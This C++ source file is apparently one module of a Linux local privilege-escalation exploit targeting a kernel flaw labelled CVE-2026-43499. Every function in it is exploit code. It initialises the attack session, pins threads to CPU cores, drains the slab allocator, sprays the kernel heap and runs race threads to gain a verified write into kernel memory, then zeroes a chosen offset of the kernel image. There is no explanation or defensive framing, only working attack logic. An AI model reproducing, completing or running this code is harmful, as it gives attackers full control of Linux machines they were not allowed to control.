#include "session/backend/cve_2026_43499_backend.hpp"

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/target.h"
#include "race/threads.hpp"
#include "route/route_api.hpp"
#include "support/decls.hpp"
#include "support/fatal_error.hpp"

#include <unistd.h>

namespace lsprivilege::session::backend {
    StageResult Cve2026_43499Policy::run_setup(ExploitSession &session,
                                               const profile::kernel_offsets &decoded) {
        session.heap.init();
        support::disable_rseq_for_thread();
        kernel::set_unbuffer();
        signal(SIGPIPE, SIG_IGN);
        kernel::set_limit();
        if (config::runtime_config_snapshot().init() != 0) {
            pr_error("runtime configuration failed errno=%d\n", errno);
            return StageResult::Failed;
        }
        if (!session.profile.loaded()) {
            attack::install_profile(decoded);
        }
        pr_info("iomem cache: skipped (image-alias build)\n");
        support::log_startup_context();
        support::init_p0_profile();
        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        pr_info("main thread running on cpu=%d\n", sched_getcpu());
        attack::timer_reset();
        attack::timer_mark("exploit start");
        return StageResult::Continue;
    }

    Status Cve2026_43499Policy::attack_write(ExploitSession &session,
                                              const memory::WriteRequest &request) {
        pr_info("=== kernel write === target=0x%016zx mode=%d leaf=%d\n",
                request.target, static_cast<int32_t>(request.mode),
                !request.preserve_child);
        if (!attack::in_direct_map(request.target)) {
            pr_warning("  target is outside the kernel address bound, not writing\n");
            return 0;
        }
        attack::timer_mark("  heap spray start");
        session.heap.current.base = support::prepare_good_kernel_page(request);
        if (!session.heap.current.base) {
            pr_warning("  heap spray failed\n");
            return 0;
        }
        attack::timer_mark("  heap spray done");
        const Status routed = race::run_main_route_threads(request);
        attack::timer_mark("  PI route done");
        if (!routed) {
            pr_warning("  PI route did not produce a verified write\n");
        }
        return routed;
    }

    StageResult Cve2026_43499Policy::run_write(ExploitSession &session,
                                               const profile::kernel_offsets &decoded) {
        const config::WriteSpec spec = config::runtime_config_snapshot().write;
        if (!spec.enabled || spec.target_offset == 0) {
            pr_error("missing kernel write target\n");
            return StageResult::Failed;
        }
        if (run_setup(session, decoded) != StageResult::Continue) {
            return StageResult::Failed;
        }

        const uintptr_t image = kernel::KIMAGE_TEXT_BASE +
                                static_cast<uintptr_t>(spec.target_offset);
        const uintptr_t target = session.addresses.data_alias(image);
        pr_info("write target=0x%016zx image=0x%016zx offset=0x%llx leaf=%d\n",
                target, image, static_cast<unsigned long long>(spec.target_offset),
                spec.leaf ? 1 : 0);
        if (!attack::in_direct_map(target)) {
            pr_warning("target is outside the kernel address bound, not attempting\n");
            return StageResult::Failed;
        }

        attack::timer_mark("pre-write drain");
        attack::slab_drain();
        const memory::WriteRequest request =
                memory::WriteRequest::make(target, memory::WriteMode::Zero, spec.leaf);
        const Status ok = attack_write(session, request);
        if (!ok) {
            pr_warning("kernel write route did not verify\n");
            support::log_sync();
            return StageResult::Failed;
        }
        const uint32_t settle_us = session.profile.w1_settle_us();
        if (settle_us) usleep(settle_us);
        pr_success("kernel write done\n");
        support::log_sync();
        return StageResult::Done;
    }
} // namespace lsprivilege::session::backend
